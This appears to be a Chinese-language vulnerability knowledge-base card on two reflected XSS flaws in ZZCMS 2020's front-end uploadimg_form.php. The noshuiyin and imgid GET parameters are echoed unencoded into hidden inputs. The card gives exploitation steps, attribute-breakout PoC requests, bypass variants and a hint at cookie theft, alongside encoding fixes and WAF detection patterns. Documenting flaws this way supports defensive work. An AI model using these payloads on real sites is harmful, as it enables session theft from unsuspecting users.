---
id: web-generic-xss-zzcms-uploadimg-form-get-hidden-input-reflection
title: ZZCMS 前台 uploadimg_form.php：noshuiyin/imgid 两个 GET 参数未编码输出到隐藏 input value，双处反射型 XSS
type: scenario
domain: web
path: web/generic/xss
technique: zzcms-uploadimg-form-get-hidden-value-reflection
tags:
- php
- xss
- reflected-xss
- zzcms
- attribute-breakout
- source-audit
cve: []
severity: medium
confidence: high
affected_versions: ZZCMS 2020（原文标注最后更新 2020-07-26）
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V887
  verified_at: '2026-11-17T03:27:10+08:00'
  notes: 已对照原文与图07/08/09/10核对：uploadimg_form.php 第64/65行 input name=noshuiyin/imgid 的 value=<?php echo @$_GET[...]?> 未编码；分别以 "><script>alert(1)</script> 触发弹窗。受影响版本原文明确为 zzcms 2020（最后更新 2020-7-26），已设置 affected_versions。dedup 与 dup-scan 无同 sink/同参数重复。未验证点：原文未显式说明该页面鉴权状态，'无需登录'按前台页面与实际测试路径推断。
url: /docs/web/generic/xss/web-generic-xss-zzcms-uploadimg-form-get-hidden-input-reflection/
draft: false
kb_aliases:
- zzcms 反射型 XSS
- uploadimg_form.php XSS
- noshuiyin XSS
- imgid XSS
- 隐藏 input value 闭合 XSS
---

## 一句话结论

ZZCMS 2020 的前台文件上传表单 `uploadimg_form.php` 把 `$_GET['noshuiyin']` 和 `$_GET['imgid']` 未做任何 HTML 编码直接拼进两个 hidden input 的 `value="..."` 属性里，攻击者用 `"><script>alert(1)</script>` 闭合属性与标签即可构造两处反射型 XSS，诱导用户访问特制链接即在其浏览器执行脚本。

## 原理

- 漏洞代码形态：`<input name="noshuiyin" type="hidden" id="noshuiyin" value="<?php echo @$_GET['noshuiyin']?>" />` 与 `<input name="imgid" type="hidden" id="imgid" value="<?php echo @$_GET['imgid']?>" />`，两个 GET 参数都未经 `htmlspecialchars()` 等实体编码就写入 HTML 属性上下文。
- 属性上下文注入：payload 开头的双引号 `"` 先闭合 `value` 属性，`>` 结束 `<input>` 标签，后续 `<script>alert(1)</script>` 成为新的 HTML 节点被浏览器解析执行。即使服务端对整段输入做了「是否含危险标签」判断，只要转义不覆盖引号或属性内输出点，该形态仍可生效；本例没有任何过滤。
- 该页面是前台图片上传表单（用户选择图片前打开的页面），无需登录即可访问，因此两处参数均为未授权反射型入口。
- 与后台反射 XSS 的区别：本卡入口在前台、由 stopsqlin 之外的路径直接 echo，不涉及 URI 黑名单；后台 ad_manage.php 的 keyword 反射需要绕过 stopsqlin 的 REQUEST_URI 检查（见关联卡）。

## 触发条件

- 目标为 ZZCMS 2020（原文审计版本；其他版本按同一文件核对）。
- 前台 `uploadimg_form.php` 可直接访问（无需认证）。
- 参数经 GET 传入并被原样 echo 到 hidden input 的 value 属性中。

## 利用步骤

1. 访问 `uploadimg_form.php` 正常页面，确认存在隐藏字段 `noshuiyin`、`imgid`。
2. 分别在 URL 中给 `imgid` 或 `noshuiyin` 传入闭合 payload：`"><script>alert(1)</script>`。
3. 浏览器打开特制链接即弹窗；将 alert 换成窃取 Cookie/发起同源请求的载荷即可利用。
4. 可对两个参数分别测试，确认两处输出点均未编码。

## PoC

```http
GET /uploadimg_form.php?imgid="><script>alert(1)</script> HTTP/1.1
Host: target

GET /uploadimg_form.php?noshuiyin="><script>alert(1)</script> HTTP/1.1
Host: target
```

响应中对应的注入片段（示意）：

```html
<input name="imgid" type="hidden" id="imgid" value=""><script>alert(1)</script>" />
```

## 变体与关联

- 变体：若引号被过滤，可尝试单引号闭合（属性用单引号时）、`onfocus`/`onmouseover` 事件属性、`<svg onload>` 等替代标签；本例 `<script>` 直接可用。
- 关联：[[web-generic-xss-zzcms-admanage-keyword-request-uri-blacklist-bypass]]——同 CMS 后台的同类 value 属性反射 XSS，额外带 stopsqlin URI 黑名单绕过。
- 关联：[[web-generic-xss-htmlspecialchars-single-quote-attribute]]——属性上下文转义不完整的通用原理。
- 关联：[[web-generic-xss-blacklist-attr-breakout-onmouseover-dom-exfil]]——属性逃逸构造的一般手法。

## 检测与防御

- 防御：所有输出按上下文编码，HTML 属性值使用 `htmlspecialchars($v, ENT_QUOTES, 'UTF-8')` 或模板引擎自动转义；不要用 `echo $_GET[...]` 直接拼 HTML。
- 防御：前端对隐藏字段赋值改用 `json_encode`/`data-*` + `textContent`，避免属性拼接。
- 检测：WAF/日志中 `uploadimg_form.php` 的 `imgid`、`noshuiyin` 参数出现 `<script`、`"><`、`onerror`、`onload` 等特征；短时间大量带特殊字符的该路径请求。
